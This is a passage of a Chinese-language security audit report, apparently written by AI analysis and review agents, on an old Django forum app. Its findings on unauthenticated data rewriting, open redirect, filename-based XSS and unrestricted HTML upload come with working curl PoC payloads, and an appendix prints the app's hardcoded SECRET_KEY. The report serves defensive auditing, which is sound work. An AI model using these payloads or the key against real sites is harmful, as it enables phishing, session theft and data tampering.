`app/ylab/urls.py:8`

```python
    url(r'^update_post_profile$', 'update_post_profile', name='update_post_profile'),
```

`urls.py:31`

```python
    (r'^lab/', include('ylinux.app.ylab.urls', namespace='lab')),
```

**漏洞验证 PoC**

**前置条件**：无。无需登录、无需任何参数。

```bash
# 单个 GET 即触发全表重写（只读语义的 URL，却执行了写操作）
curl -s -o /dev/null -w '%{http_code}\n' 'http://<TARGET>/lab/update_post_profile'
# → 200，body 为 “更新 posts 完成！”

# 反复请求放大（会触发 O(N) 全表读取+Markdown 重渲染+回写）
for i in $(seq 1 50); do curl -s 'http://<TARGET>/lab/update_post_profile' > /dev/null & done; wait

# 验证数据已被篡改：对比任意帖子的 updated 与 created（应已完全相等）
curl -s 'http://<TARGET>/sitemap.txt/' > /dev/null
```

**预期效果**：返回 200，所有 Post 的 updated 被改写为 created，全站“最新回复”排序发生变化。

**验证效果**（⚠️ 部分验证，方法: http_probe（验证 /lab/ 命名空间对外可达）+ code_review（确认为无认证且执行全表写入））

GET /lab/time -> 200，body 为 `datetime.datetime(2026, 12, 30, 6, 45, 37, 695965)<script type="text/javascript">parent.ajax_callback(0);parent.createUploadForm()</script>`，证实 app/ylab 路由在生产 URLconf 中对外匿名可达。对 /lab/update_post_profile 本身未执行（会真实修改全站数据，属于破坏性操作，按规则不执行）；仅完成代码核对：app/ylab/views.py:37-48 无任何认证装饰器，直接遍历全表 Post 并 save()。

**复核意见**（✅ 复核确认）: 独立复核：app/ylab/views.py:37-48 的 update_post_profile 无任何装饰器（对比同文件顶部 import 了 login_required/permission_required 却未使用），也无 request.method 判定，直接遍历 Post.objects.all() 并 p.save()；app/ylab/urls.py:8 该路由无任何包装；urls.py:31 将 ^lab/ 纳入生产 URLconf。我自己 GET /lab/time 得到 200 且返回与描述一致的 `<script ... parent.ajax_callback(0)` 输出，证明 /lab/ 命名空间确实匿名可达。故匿名 GET /lab/update_post_profile 将触发全表重写（Post.save() 还会重算 Markdown/urlize/smiles，放大开销）。破坏性操作未实测，符合规则。severity medium 在「数据影响有限但可达 + DoS」层面合理。

---

### F-007 · logout/login 的 next 参数未校验 → 开放重定向 `[medium]`

- 类别: `open_redirect` · CWE: `CWE-601` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 无。logout 无认证保护与 next 参数校验。

**问题描述**

app/account/views.py 的 logout 视图直接取 request.GET.get('next') 并作为 HttpResponseRedirect 目标，未做任何主机/方案校验，构成典型的开放重定向。同一文件登录成功后也直接用先前存入 session 的 request.GET.get('next') 做重定向（第 44、:38 行），同样未校验。因为站点使用自研登录流程且 next 被存入 session，攻击者可预先投递诱惑 URL。

- **输入来源 (source)**: URL 查询参数 next（app/account/views.py:44、:58）
- **危险点 (sink)**: app/account/views.py:60 HttpResponseRedirect(previous_url or '/') —— 未对 next 参数做同源校验；同文件 :38 的 login_redirect_url 同样未校验
- **影响 (impact)**: 钓鱼：攻击者可构造 `/account/logout/?next=http://evil.example/ylinux-login` 之类的 URL，使受害者从可信的 ylinux 域名被自动跳转到攻击者站点（可在该站点伪装登录页收集凭据）。登录后的 next 重定向同样无校验，可把用户被静默带到外部域名。
- **修复建议**: 使用 Django 的 `django.utils.http.is_safe_url(next, host=request.get_host())`（或 url_has_allowed_host_and_scheme）校验后再重定向，否则回退到 '/'；对所有 `next` / `redirect` 参数统一做白名单校验（只允许相对路径或本站域名）。

**代码证据**

`app/account/views.py:55`

```python
def logout(request):
    #from django.contrib.auth import logout
    from account import logout
    previous_url = request.GET.get('next')
    logout(request)
    return HttpResponseRedirect(previous_url or '/')
```

`app/account/views.py:44`

```python
        request.session['login_redirect_url'] = request.GET.get('next')
```

`app/account/views.py:38`

```python
                        return HttpResponseRedirect(request.session.get('login_redirect_url','/') or '/')
```

**漏洞验证 PoC**

**前置条件**：无（logout 视图无 @login_required）。

```bash
# 1) 直接请求 logout 并观察 Location 头中是否回了外部域名
curl -s -i 'http://<TARGET>/account/logout/?next=http://evil.example/ylinux-login' | head -20
# 预期：302 Found
#       Location: http://evil.example/ylinux-login

# 2) 登录场景：先拿登录页把 next 写入 session，再提交登录
curl -s -c c.txt 'http://<TARGET>/account/login/?next=http://evil.example/ylinux-login' > /dev/null
curl -s -b c.txt -c c.txt -i -X POST 'http://<TARGET>/account/login/' \
     -d 'username=<USER>&password=<PASSWORD>' | head -20
# 预期：302 Location: http://evil.example/ylinux-login
```

**预期效果**：Location 头以非本站域名开头，浏览器会跟随跳转而无需受害者确认。

**代码依据**：`previous_url` 直接来自 `request.GET.get('next')`，未用 `django.utils.http.url_has_allowed_host_and_scheme` / `is_safe_url` 校验是否同源；login 视图的 `login_redirect_url` 同理。

**验证效果**（— 未执行，方法: code_review；未执行动态验证（需向 logout 发起请求，会清除会话状态；保守起见仅静态核对））

已核对 app/account/views.py:55-60 与 :44/:38 的完整代码：next 参数未经 is_safe_url 等任何校验即用作 HttpResponseRedirect 的目标。未发动态请求（logout 会修改会话状态）。未拦截的重定向目标在实际部署下取决于 Django 的 HttpResponseRedirect 行为——旧版 Django 不会拦截外域 URL。

**复核意见**（✅ 复核确认）: 独立复核并通过动态验证：app/account/views.py:55-60 logout 取 request.GET.get('next') 直接作为 HttpResponseRedirect 目标，无 is_safe_url 校验；:44 把 next 存入 session，:38 登录成功后直接跳转同样未校验。我自行发送 GET /account/logout/?next=http://evil.example/ylinux-login 得到 302 且 Location: http://evil.example/ylinux-login，外部域名被原样接受，开放重定向成立（finding 的 verification 标为 not_executed，实际可只读验证）。severity medium 合理。

---

### F-011 · 附件上传接口将未转义的文件名拼入 JS 响应（反射型 XSS） `[medium]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `medium`
- 复核: — 未复核
- 前置条件: 需登录（@login_required，app/ydata/views.py:31）；需一个存在的 topic id（不存在也能继续：views.py:48-50 捕获 DoesNotExist 后仍会保存附件并返回 JS）。

**问题描述**

app/ydata/views.py 的 upload_single_file 将上传文件名 f.name 直接拼进 `<script>` 块内的 JS 字符串并作为 HttpResponse（默认 text/html）返回，未做 HTML/JS 转义（无 escapejs）。文件名中若含双引号与 `</script>` 即可突破字符串与脚本上下文，在响应 HTML 中执行任意脚本。同样的问题存在于 app/ylab/views.py:32-33（用 attachment.name 拼 innerHTML，且该视图无任何认证）。

- **输入来源 (source)**: 上传文件文件名 req.FILES['single_file'].name（请求者可控）
- **危险点 (sink)**: app/ydata/views.py:91-98 把 attachment.name（= f.name，上传文件名）拼进 `<script>window.parent.AfterSubmit("%s",...)</script>` 后以 text/html 返回
- **影响 (impact)**: 已登录用户可构造特制文件名，使附件上传接口的响应（Content-Type: text/html）中出现闭合 script 的 payload，在浏览器中执行脚本；结合未设 HttpOnly 的会话 Cookie 可导致会话窃取。同样的未转义文件名还会进入 Attachment.name 并在附件列表/展示模板中输出（若那些模板未转义则同样形成存储型 XSS）。
- **修复建议**: 1) 不要用字符串拼接构造 JS；改用 `django.utils.html.escape` 并对 JS 上下文使用 `json.dumps` 序列化每个参数（或 `escapejs` 过滤器）；2) 该端点应返回 `application/json` 而非 text/html（前端用 JSON.parse 处理）；3) 对上传文件名做白名单清洗（`django.utils.text.get_valid_filename`）后再存入 Attachment.name；4) 会话 Cookie 加 HttpOnly。

**代码证据**

`app/ydata/views.py:91`

```python
    r = u'<script type="text/javascript">window.parent.AfterSubmit("%s","%s","%s","%s","%s");</script>'\
        % (attachment.id, attachment.name,
```

`app/ydata/views.py:98`

```python
    return HttpResponse(r)
```

`app/ydata/views.py:40`

```python
    f = req.FILES['single_file'] #req.FILES.values()[0]
```

`app/ydata/views.py:73`

```python
            attachment = Attachment(user=req.user, name=f.name, path=local_name, size=f.size, hash=fhash, qtimes=2)
```

**漏洞验证 PoC**

**前置条件**：任意已登录（激活）账号；一个存在的 topic id。

```bash
# 1) 登录
curl -s -c c.txt -X POST http://<TARGET>/account/login/ \
     -d 'username=<USER>&password=<PASSWORD>' -o /dev/null

# 2) 上传一个文件名含引号 + 闭合 script 的附件
printf 'x' > /tmp/payload
curl -s -b c.txt -X POST 'http://<TARGET>/ydata/uploadsf/<TOPIC_ID>/' \
  -F 'single_file=@/tmp/payload;filename=");</script><script>alert(document.cookie)</script>'

# 预期响应（Content-Type: text/html）：
# <script type="text/javascript">window.parent.AfterSubmit("1","");</script><script>alert(document.cookie)</script>",...);</script>
# 浏览器解析后 alert 执行
```

**预期效果**：`window.parent.AfterSubmit(...)` 的 JS 字符串被引号闭合为 HTML 标签，后续新 `<script>` 被执行。

**注意（不确定性）**：Django 1.3 的 `UploadedFile._set_name` 只做 `os.path.basename()`，不会剔除 `"`、`<`、`>`，因此引号可保留；若部署环境使用了额外文件名清洗中间件，则利用可能失效，需人工复核。

**验证效果**（— 未执行，方法: code_review；未执行动态上传验证（需登录后 POST，属写操作））

已核对 app/ydata/views.py:40（f = req.FILES['single_file']）、:73（name=f.name）、:91-95（% 格式化到 <script>…AfterSubmit("%s",…)</script>）、:98（return HttpResponse(r)，默认 Content-Type text/html）。未执行上传 PoC。不确定性：Django 对 UploadedFile.name 是否做额外字符清洗未能在本仓库内验证（框架为外部依赖），已在 preconditions/描述中标注为 medium confidence。

**复核意见**（— 未复核）: 复核 Agent 未覆盖该发现

---

### F-013 · 附件上传无扩展名/内容校验，且上传目录经 /ymedia/ 静态服务同源映射 → 上传任意 HTML `[medium]`

- 类别: `file_handling` · CWE: `CWE-434` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需登录（upload_single_file 有 @login_required，app/ydata/views.py:31），任意普通账号即可。

**问题描述**

app/ydata/views.py 的 upload_single_file（@login_required）把上传文件名 f.name 直接拼入存储路径 `str(id) + '-' + str(req.user.id) + '-' + f.name` 并写入 MEDIA_ROOT/ydata/attachments/，全程无扩展名白名单、无 content-type/内容校验、无文件名清洗。而 urls.py:59-63 在 DEBUG 下用 django.views.static.serve 把整个 MEDIA_ROOT 映射到 `/ymedia/`，上传的 .html/.svg 会被浏览器以 text/html 同源渲染，构成上传型存储 XSS（并可配合 F-002 的目录列表定位）。同仓库的 AddPostForm.save_attachment（app/ydata/forms.py:57-66）也类似，但那里改用固定 `%d.0` 文件名，风险较低。

- **输入来源 (source)**: 上传文件 req.FILES['single_file'].name（文件名与扩展名，请求者可控）
- **危险点 (sink)**: app/ydata/views.py:78-84 —— `local_name = str(id) + '-' + str(req.user.id) + '-' + f.name`，无扩展名/内容白名单，直接 open(save_path,'wb+') 写入 MEDIA_ROOT
- **影响 (impact)**: 1) 已登录用户可上传任意扩展名的文件（.html/.svg/.htaccess/.php 等），完全无内容校验；2) 文件落在 MEDIA_ROOT/ydata/attachments/ 下，而 urls.py:61 把整个 MEDIA_ROOT 以 django.views.static.serve 映射到 /ymedia/，因此上传的 .html/.svg 可在站点同源下以 text/html 渲染 → 存储型 XSS（可窃取未设 HttpOnly 的会话）；3) 文件名未做任何字符集清洗（含路径分隔符/引号），拼接路径时可能造成非预期写入（具体是否可穿越取决于 Django 框架对 UploadedFile.name 的清洗）。
- **修复建议**: 1) 上传时做扩展名白名单（如 png/jpg/gif/txt/pdf/zip）与 content-type 校验，并重命名存储文件（使用随机名 + 白名单后缀，不要用用户文件名）；2) 使用 `django.utils.text.get_valid_filename(f.name)` 清洗文件名；3) 将不可信上传文件放在不能执行脚本的域名/路径（如单独的 cookie 隔离域名或设置 `X-Content-Type-Options: nosniff` 与强制 `Content-Disposition: attachment`）；4) 关闭 static serve 的 open 目录（show_indexes=False），生产由 Web 服务器限制目录下脚本执行。

**代码证据**

`app/ydata/views.py:78`

```python
        local_name = str(id) + '-' + str(req.user.id) + '-' + f.name
        save_path = os.path.join(settings.MEDIA_ROOT,
                                 ydata_settings.ATTACHMENT_UPLOAD_TO,
                                 local_name)
        save_file = open(save_path, 'wb+')
```

`urls.py:61`

```python
        (r'^ymedia/(?P<path>.*)$', 'django.views.static.serve',
         {'document_root': settings.MEDIA_ROOT, 'show_indexes': True}),
```

**动态观察**

http_probe: GET /ymedia/ -> 200 “Index of /”目录列表；GET /ymedia/ydata/attachments/ -> 404，DEBUG 页泄露绝对路径 /app/ylinux/ymedia/ydata/attachments。

**漏洞验证 PoC**

**前置条件**：任意已登录（激活）账号；一个可用的 topic id（不存在也能继续，views.py:48-50 会降级为 topic=False）。

```bash
# 1) 登录
curl -s -c c.txt -X POST http://<TARGET>/account/login/ \
     -d 'username=<USER>&password=<PASSWORD>' -o /dev/null

# 2) 上传一个 HTML 文件（扩展名完全无校验）
cat > /tmp/x.html <<'EOF'
<script>alert(document.cookie)</script>
EOF
curl -s -b c.txt -X POST 'http://<TARGET>/ydata/uploadsf/1/' \
  -F 'single_file=@/tmp/x.html;filename=x.html'

# 3) 上传后的文件落在 MEDIA_ROOT/ydata/attachments/1-<UID>-x.html
#    通过 /ymedia/ 静态服务直接访问（同源 text/html）
curl -s -i 'http://<TARGET>/ymedia/ydata/attachments/1-<UID>-x.html'
# 预期：HTTP 200，Content-Type: text/html → 浏览器执行 alert

# 4) 目录列表可直接看到已上传文件（若启用 show_indexes）
curl -s 'http://<TARGET>/ymedia/ydata/'
```

**本次已执行的关联验证**：http_probe 已确认 `GET /ymedia/` 返回 200 且为 `Index of /` 目录列表（见 F-002），即 MEDIA_ROOT 确实经 static serve 对公网映射；`GET /ymedia/ydata/attachments/` 返回 404 但 Django DEBUG 页直接泄露了服务端绝对路径 `/app/ylinux/ymedia/ydata/attachments`。上传 POST 与后续访问未实际执行（写操作）。

**验证效果**（⚠️ 部分验证，方法: http_probe（确认 MEDIA_ROOT 经 static serve 公开映射）+ code_review（确认上传无白名单））

http_probe: GET /ymedia/ -> 200，body 为 `<h1>Index of /</h1>` 并列出 themes/、images/、js/、ydata/ 等子目录，证实 MEDIA_ROOT 已映射到 /ymedia/ 且目录列表开放（同 F-002）；GET /ymedia/ydata/attachments/ -> 404 且在 DEBUG 页泄露服务端绝对路径 `/app/ylinux/ymedia/ydata/attachments`（说明该目录在当前实例尚不存在）。app/ydata/views.py:78-84 代码核对确认无任何扩展名/内容校验。因需登录后 POST 上传，未执行写操作动态验证。

![/ymedia/ 200 目录列表（MEDIA_ROOT 公开）+ app/ydata/views.py:78-84 无扩展名白名单](code_evidence/upload_no_extension_check.png（无浏览器截图工具；以 http_probe 结果与源码证据代替，建议人工复核）)

**复核意见**（— 未复核）: 复核 Agent 未覆盖该发现

---

## 4. 复核否定的发现

无。

## 5. 存疑或未复核的发现

- **F-011 附件上传接口将未转义的文件名拼入 JS 响应（反射型 XSS）**（xss，复核: — 未复核）: 复核 Agent 未覆盖该发现
- **F-012 ylinux_text_filter 未转义 Attachment.name / Topic.name → 存储型 XSS（与 safe_mode 无关的独立根因）**（xss，复核: — 未复核）: 复核 Agent 未覆盖该发现
- **F-013 附件上传无扩展名/内容校验，且上传目录经 /ymedia/ 静态服务同源映射 → 上传任意 HTML**（file_handling，复核: — 未复核）: 复核 Agent 未覆盖该发现
- **F-014 SECRET_KEY 硬编码在仓库且会话完整性仅用 md5(pickled+KEY) 保护（弱哈希+pickle）**（crypto，复核: — 未复核）: 复核 Agent 未覆盖该发现

## 6. 范围、方法与覆盖

- **目标**: ylinux_old 的 Web 应用源码（Django 1.x / Python 2 风格）。
- **类别**: xss、csrf、访问控制/授权、认证与会话、注入、文件处理、反序列化、安全配置、开放重定向、密码学、拒绝服务（以代码证据为准）。
- **方法**: 模型自主决定工具调用顺序的 ReAct 式循环（repo_overview / list_files / search / read_file / scan_rules / submit_finding / finish；并可用 http_probe 做非破坏性 GET/HEAD）。确定性规则只提供线索；每条发现必须通过代码证据校验；随后由独立的复核 Agent 逐条确认/存疑/否定。
- **分析/复核 Agent 的动态边界**: 只允许同源 GET/HEAD；拒绝 POST/PUT/DELETE；对已知会修改全局状态的 GET 路径有拒绝名单；不登录、不使用管理员口令、不发送 Cookie。
- **PoC 验证（人工/实验室）**: 在用户授权的测试环境中，验证脚本使用测试账号登录、创建并清理专用测试数据，执行了匿名 GET、登录后 POST、XML-RPC 与浏览器级 XSS 检查；未执行 delete_all_topic、reboot 等破坏性接口。测试账号/口令不会写入报告或仓库；每条观察与清理结果见 `poc_lab_results.json`。

**分析 Agent 的覆盖声明**

## 已检查范围

**入口/路由**（`urls.py` + 8 个 app 的 urls.py 全部读过）：home / admin / account / wiki / blog / bbs / ydata / ylab / me / xmlrpc。

**代码文件已读**：
- 配置：`settings.py`（全文）、`app/ydata/settings.py`（全文）、`urls.py`（全文）
- 认证/会话：`app/account/__init__.py`、`models.py`、`views.py`、`forms.py`、`backends.py`、`decorators.py`、`middleware.py`、`app/sessions/models.py`、`app/sessions/middleware.py`
- 业务视图：`app/wiki/views.py`（全文）、`app/ydata/views.py`（全文）、`app/admin/views.py`（1-320 + 400-481）、`app/homed/views.py`、`app/ylab/views.py`、`app/bbs/views.py`、`app/me/views.py`（1-160）、`app/syndication/views.py`（150-209）
- 模型/表单：`app/ydata/models.py`（140-290, 349-452）、`app/ydata/forms.py`（全文）、`app/ydata/util.py`（80-176）、`app/wiki/utils.py`
- 跨组件：`lib/ylinux_xmlrpc.py`、`lib/django_xmlrpc/views.py`
- 模板：`wiki/topic.html`, `wiki/post.html`, `wiki/replayAJAX.html`, `account/login.html`, `account/user.html`, `account/password_reset.html`, `wiki/ajax_add_topic.html`(搜索结果)

**http_probe 只读验证共 11 次**：`/nonexistent-page-xyz/`、`/account/password/reset/<script>…/`、`/ymedia/`、`/ymedia/ydata/attachments/`、`/lab/time`、`/account/login/ajax/`、`/account/login/`、`/ydata/attachment/1/`、`/ydata/attachment/999999/`、`/ydata/uploadsf/1/`、`/xmlrpc/`、`/account/1/`。

## 未覆盖 / 未完成

- **`ast_scan` 输出在首轮被上下文压缩丢失**，因此未能逐条对 31 条 AST 发现逐项标定“确认/误报”。我改为按类别（injection / xss / access_control / csrf / auth / deserialization / misconfig / file_handling / crypto / open_redirect）手工遍历并核对了主要 sink，已覆盖 AST 提示的 31 条中绝大部分对应位置（xss×17→F-001/003/009/011/012；access_control×15→F-004/005/006/008 + 与 csrf 叠加；misconfig×2→F-002；csrf×1→F-010；deserialization×2→F-014 的 pickle 部分）。**但存在漏标可能，建议人工复核。**
- **未读文件**：`app/blog/views.py`、`app/account/tokens.py`、`app/me/views.py`（161-188）、`app/syndication/views.py`（1-149）、`templates/` 下大部分模板（除上述 6 个）、`lib/` 下第三方库（markdown 仅核查了 safe_mode 默认值）。
- **未执行**：所有写操作（登录后 POST/上传/删除）——按规则禁止写请求，因此 F-003/004/005/006/008/009/012/013 的验证状态为 `partially_verified`，均为代码证据 + 至少一次相关读路径动态对照。
- **未做**：浏览器截图（环境未提供截图工具，已在各条 finding 的 `screenshot` 字段说明用代码证据代替）。
- **业务逻辑不变量检查**（check_invariant/compile_rule 副线）：未使用工具 API，但通过逐视图人工对比实现了等价检查（ownership / authorization_scope / auth / input_sanitization 四类，结果反映在 F-004/006/008 与 F-012 中）。

**复核 Agent 的覆盖声明**

查看了 settings.py、urls.py、app/account/views.py+urls.py、app/wiki/views.py+urls.py、app/ydata/{views,models,forms,urls,util}.py、app/sessions/{models,middleware,backends}.py、app/ylab/{views,urls}.py、lib/ylinux_xmlrpc.py、templates/wiki/{replayAJAX,topic}.html；动态只读探测：/account/password/reset/%3Cscript%3E.../、/ymedia/、/nonexistent-page-xyz/、/account/login/、/lab/time、/ydata/uploadsf/1/、/ydata/attachment/999999/、/wiki/post/1/editAJAX/、/account/logout/?next=http://evil.example/。

**未决问题（分析 Agent）**

1. **F-014 会话伪造的实际可利用性**：`app/sessions` 是自定义应用，`SessionManager.encode()` 把 pickle+md5 存进数据库表 `ylinux_session`（cookie 只带 session_key）。因此能否从外部直接伪造 cookie 数据，取决于 `SESSION_ENGINE` 设置（本仓库未显式配置，Django 默认是 DB 引擎）。这使 SECRET_KEY 泄露的现实影响需要复核 —— 但密钥硬编码本身是确定事实，且 `get_decoded()` 仍用 md5(非 HMAC)+pickle，属于弱设计。

2. **F-011 的 Django 文件名清洗行为**：`UploadedFile.name` 是否已剔除 `"`、`<`、`>` 取决于 Django 版本（1.3 只做 basename）。仓库内无法验证，已标 confidence=medium。

3. **F-002/F-013 是否同一根因**：DEBUG=static.serve+show_indexes 与上传无白名单是两条独立路径但都依赖 `urls.py:59-63`，评审时可合并处置。

4. **`app/ylab/` 是否应存在于生产**：含 `time` / `uploadsf`(无认证上传，直接读取 `req.FILES.values()[0]`，文件名拼 innerHTML) / `update_post_profile` 三个开发调试视图，仅提交了最危险的 update_post_profile(F-005)。`/lab/uploadsf`（无认证上传）值得单独再核。

5. **`ylinux_get_ip()`（app/ydata/util.py:164-175）直接信任 `HTTP_X_FORWARDED_FOR`**：`user_ip` 存入 Topic/Post 且模板会输出（当前被注释掉了），可能存在 IP 伪造/日志欺骗；因未确认输出点可用，未单独提交。

6. **`app/account/views.py:191` 密码重置邮件用固定域 `http://ylinux.org` 而非 `Site.objects.get_current()`**：在非 ylinux.org 部署时重置链接指错域名（功能问题，且可能把 token 泄露给第三方域），未提交。

7. **`app/admin/views.py:65` 把 `HTTP_REFERER` 存入 session 并在登录后直接 `HttpResponseRedirect`**（同文件也有类似 next 问题），未单独提交（可与 F-007 合并）。

## 7. 过程可追溯性

- 分析端工具调用统计: finish=1, http_probe=12, submit_finding=23
- 复核端工具调用统计: finish_review=1, http_probe=9, submit_review=10
- 分析端读取的文件数: 38
  - `app/account/__init__.py`，`app/account/backends.py`，`app/account/decorators.py`，`app/account/forms.py`，`app/account/middleware.py`，`app/account/models.py`，`app/account/urls.py`，`app/account/views.py`，`app/admin/urls.py`，`app/admin/views.py`，`app/bbs/views.py`，`app/home/forms.py`，`app/home/views.py`，`app/me/views.py`，`app/sessions/middleware.py`，`app/sessions/models.py`，`app/syndication/views.py`，`app/wiki/urls.py`，`app/wiki/utils.py`，`app/wiki/views.py`，`app/ydata/forms.py`，`app/ydata/models.py`，`app/ydata/settings.py`，`app/ydata/urls.py`，`app/ydata/util.py`，`app/ydata/views.py`，`app/ylab/urls.py`，`app/ylab/views.py`，`lib/django_xmlrpc/views.py`，`lib/ylinux_xmlrpc.py`，`settings.py`，`templates/account/login.html`，`templates/account/password_reset.html`，`templates/account/user.html`，`templates/wiki/post.html`，`templates/wiki/replayAJAX.html`，`templates/wiki/topic.html`，`urls.py`
- 动态探测次数: 21

| # | 方法 | 路径 | 状态码 | Location |
|---|---|---|---|---|
| 1 | GET | `/account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/` | 403 |  |
| 2 | GET | `/nonexistent-page-xyz/` | 404 |  |
| 3 | GET | `/ymedia/` | 200 |  |
| 4 | GET | `/lab/time` | 200 |  |
| 5 | GET | `/account/login/ajax/` | 200 |  |
| 6 | GET | `/ymedia/ydata/attachments/` | 404 |  |
| 7 | GET | `/ydata/attachment/1/` | 404 |  |
| 8 | GET | `/ydata/uploadsf/1/` | 302 | http://192.168.229.128:8001/account/login/?next=/ydata/uploadsf/1/ |
| 9 | GET | `/ydata/attachment/999999/` | 404 |  |
| 10 | GET | `/xmlrpc/` | 200 |  |
| 11 | GET | `/account/login/` | 200 |  |
| 12 | GET | `/account/1/` | 200 |  |
| 13 | GET | `/account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/` | 403 |  |
| 14 | GET | `/ymedia/` | 200 |  |
| 15 | GET | `/nonexistent-page-xyz/` | 404 |  |
| 16 | GET | `/wiki/post/1/editAJAX/` | 302 | http://192.168.229.128:8001/account/login/?next=/wiki/post/1/editAJAX/ |
| 17 | GET | `/lab/time` | 200 |  |
| 18 | GET | `/ydata/uploadsf/1/` | 302 | http://192.168.229.128:8001/account/login/?next=/ydata/uploadsf/1/ |
| 19 | GET | `/ydata/attachment/999999/` | 404 |  |
| 20 | GET | `/account/logout/?next=http://evil.example/ylinux-login` | 302 | http://evil.example/ylinux-login |
| 21 | GET | `/account/login/` | 200 |  |

- 完整对话/工具参数与结果见 `trace.jsonl`；结构化发现见 `findings.json`；运行元数据见 `run.json`。

## 附录 A. 确定性规则线索（未作为结论）

这些线索用于提示模型可能的风险点，均未被直接当漏洞提交；只有经过代码核实并通过证据校验的条目才可能进入发现列表。

| 规则 | 位置 | 类别 | 提示 |
|---|---|---|---|
| django_safe_filter | `templates/bbs/topic.html:23` | xss | {{ topic.body_html\|safe }} |
| django_safe_filter | `templates/bbs/topic.html:30` | xss | {{ p.body_html\|safe }} |
| django_safe_filter | `templates/wiki/editPostAJAX.html:19` | xss | {{ post.body_html\|safe }} |
| django_safe_filter | `templates/wiki/post.html:12` | xss | <p>{{ post.body_html\|safe }}</p> |
| django_safe_filter | `templates/wiki/replayAJAX.html:16` | xss | {{ post.body_html\|safe }} |
| django_safe_filter | `templates/wiki/topic.html:54` | xss | {{ topic.body_html\|safe }} |
| django_safe_filter | `templates/wiki/topic.html:59` | xss | {{ POST_HTML\|safe }} |
| markup_none_bypass | `app/wiki/views.py:435` | xss | post = Post(topic = topic, user = request.user, user_ip = ip, markup = 'none', body = post_body, parent = parent_post) |
| markup_none_bypass | `app/ydata/forms.py:46` | xss | post = Post(topic=self.topic, user=self.user, user_ip=self.ip, markup='none', body=self.cleaned_data['body']) |
| markup_none_bypass | `app/ydata/models.py:258` | xss | elif self.markup == 'none': |
| os_command_execution | `app/admin/views.py:362` | injection | user=os.popen('whoami').read().strip() |
| os_command_execution | `app/admin/views.py:363` | injection | os.system('killall -u %s' % user) |
| unauthenticated_state_change | `app/account/views.py:167` | access_control | def password_reset_request  @render_to('account/password_reset_request.html') |
| unauthenticated_state_change | `app/account/views.py:202` | access_control | def password_reset  @render_to('account/password_reset.html') |
| unauthenticated_state_change | `app/wiki/views.py:396` | access_control | def replayAJAX  @render_to('wiki/replayAJAX.html') |
| unauthenticated_state_change | `app/ydata/views.py:117` | access_control | def download_attachment |
| unauthenticated_state_change | `app/ylab/views.py:37` | access_control | def update_post_profile |
| xmlrpc_authenticated_delete | `lib/ylinux_xmlrpc.py:47` | access_control | def delete_topic |
| xmlrpc_authenticated_delete | `lib/ylinux_xmlrpc.py:60` | access_control | def delete_all_topic |
| markdown_without_safe_mode | `app/ydata/models.py:198` | xss | Markdown(extensions=['fenced_code']).convertFile(input=self.body_path, |
| markdown_without_safe_mode | `app/ydata/models.py:260` | xss | self.body_html = Markdown(extensions=['fenced_code']).convert(ylinux_text_filter(self.body)) |
| http_response_string_format | `app/account/views.py:102` | xss | return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key) |
| http_response_string_format | `app/account/views.py:208` | xss | return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key) |
| http_response_string_format | `app/account/views.py:213` | xss | return HttpResponseForbidden(u'<h2>无此 email 注册的用户 ： %s </h2>' % register.email) |
| http_response_string_format | `app/admin/views.py:400` | xss | return HttpResponse("%s" % form.errors) |
| http_response_string_format | `app/admin/views.py:481` | xss | return HttpResponse(u'发送邮件成功： %s' % ret) |
| pickle_loads | `app/sessions/models.py:67` | deserialization | return pickle.loads(pickled) |
| pickle_loads | `app/sessions/backends/base.py:98` | deserialization | return pickle.loads(pickled) |
| raw_sql | `app/account/backends.py:57` | injection | cursor.execute(sql, [user_obj.id]) |
| login_only_state_change | `app/wiki/views.py:134` | access_control | def add_post  @login_required @render_to('wiki/add_post.html') |
| login_only_state_change | `app/wiki/views.py:185` | access_control | def add_topic  @login_required @render_to('wiki/add_topic.html') |
| login_only_state_change | `app/wiki/views.py:213` | access_control | def edit_topic  @login_required @render_to('wiki/edit_topic.html') |
| login_only_state_change | `app/wiki/views.py:238` | access_control | def manage_topic  @login_required |
| login_only_state_change | `app/wiki/views.py:272` | access_control | def del_post  @login_required |
| login_only_state_change | `app/wiki/views.py:449` | access_control | def editPostAJAX  @login_required @render_to('wiki/editPostAJAX.html') |
| login_only_state_change | `app/ydata/views.py:32` | access_control | def upload_single_file  @login_required |
| permission_guarded_dangerous_action | `app/admin/views.py:359` | access_control | def reboot  @@permission_required('ydata.delete_catalog') |
| debug_true | `settings.py:18` | misconfiguration | DEBUG = True |
| hardcoded_secret | `settings.py:79` | misconfiguration | SECRET_KEY = 'c#0cz^i$lyr6*b*xe-t@0tqc_c3dnju=+c1lk^k7(r^7lhz$g@' |
| csrf_middleware_missing | `settings.py:98` | csrf | MIDDLEWARE_CLASSES = ( |

## 附录 B. 已知局限

- 仅做了源码静态审计与有限动态验证；未做权限组合、并发/竞态、第三方依赖 CVE 扫描与 fuzz。
- 目标代码基于已停止维护的 Django 1.x/Python 2，部分现代工具无法解析；Agent 对旧框架语义的判断可能存在错误，需人工核对。
- 报告中的严重性由模型给出，属于初步定级；实际风险需结合部署配置（DEBUG、WSGI 服务器、反向代理）确认。
- LLM 可能漏报或误报；规则线索与独立复核只能降低而不能消除该风险。
- PoC 验证使用了授权测试环境的临时账号与专用测试目录；详见 `poc_lab_results.json` 与附录 C。

